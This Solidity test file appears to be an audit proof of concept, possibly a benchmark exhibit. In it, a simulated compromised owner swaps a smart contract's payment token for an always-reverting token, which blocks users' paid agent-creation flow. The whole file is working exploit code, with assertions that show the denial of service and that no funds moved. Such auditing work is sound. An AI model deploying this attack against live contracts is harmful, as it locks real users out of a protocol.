// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract BadToken_432_L07b1_r3 {
    function transferFrom(address, address, uint256) external pure returns (bool) {
        revert("bad token");
    }
    function transfer(address, uint256) external pure returns (bool) {
        revert("bad token");
    }
    function approve(address, uint256) external pure returns (bool) {
        revert("bad token");
    }
}

contract Exploit_432_L07b1_r3 is ExhibitHarness {
    address constant USER1 = address(0xB0B1);
    address constant USER2 = address(0xB0B2);
    address constant ATTACKER = address(0xA77AC4);
    address constant FEE = address(0xFEE);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _impact("dos_blocked", 1);

        _victim(USER1);
        _victim(USER2);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        // Normal setup: enable mockToken as payment token with cost
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setFeeCollectionWalletAddress(FEE);

        mockToken.mint(USER1, 1000e18);
        mockToken.mint(USER2, 1000e18);
        vm.prank(USER1);
        mockToken.approve(address(blueprint), 1000e18);
        vm.prank(USER2);
        mockToken.approve(address(blueprint), 1000e18);

        // Probe 1: legitimate paid flow succeeds
        bytes memory data1 = abi.encodeWithSignature(
            "createAgentWithToken(bytes32,string,address,string,address)",
            bytes32(uint256(1)), "prop", address(0), "url", address(mockToken)
        );
        vm.prank(USER1);
        bool okBefore = _probe("paidFlow", address(blueprint), data1);
        assertTrue(okBefore, "before probe failed");

        // Record exact balances before the attack
        uint256 user2Before = mockToken.balanceOf(USER2);
        uint256 feeBefore = mockToken.balanceOf(FEE);

        // Simulate compromised owner key: transfer ownership to attacker
        blueprint.transferOwnership(ATTACKER);

        // Attack: remove real payment token, add reverting token as sole payment address
        BadToken_432_L07b1_r3 bad = new BadToken_432_L07b1_r3();
        vm.startPrank(ATTACKER);
        blueprint.removePaymentAddress(address(mockToken));
        blueprint.addPaymentAddress(address(bad));
        blueprint.setCreateAgentTokenCost(address(bad), 100e18);
        vm.stopPrank();

        // Contract accepts a non-ERC20 reverting contract without validation
        assertTrue(blueprint.paymentAddressEnableMp(address(bad)), "bad token not enabled");

        // Prove the bad token itself reverts on transferFrom
        vm.expectRevert("bad token");
        bad.transferFrom(address(this), address(this), 1);

        // Probe 2: fresh legitimate flow with original token now reverts
        bytes memory data2 = abi.encodeWithSignature(
            "createAgentWithToken(bytes32,string,address,string,address)",
            bytes32(uint256(2)), "prop", address(0), "url", address(mockToken)
        );
        vm.prank(USER2);
        bool okAfter = _probe("paidFlow", address(blueprint), data2);
        assertFalse(okAfter, "after probe should fail");

        // Exact balance delta: the blocked flow moved no funds (DoS, not theft)
        assertEq(mockToken.balanceOf(USER2), user2Before, "user2 balance changed unexpectedly");
        assertEq(mockToken.balanceOf(FEE), feeBefore, "fee balance changed unexpectedly");
    }
}
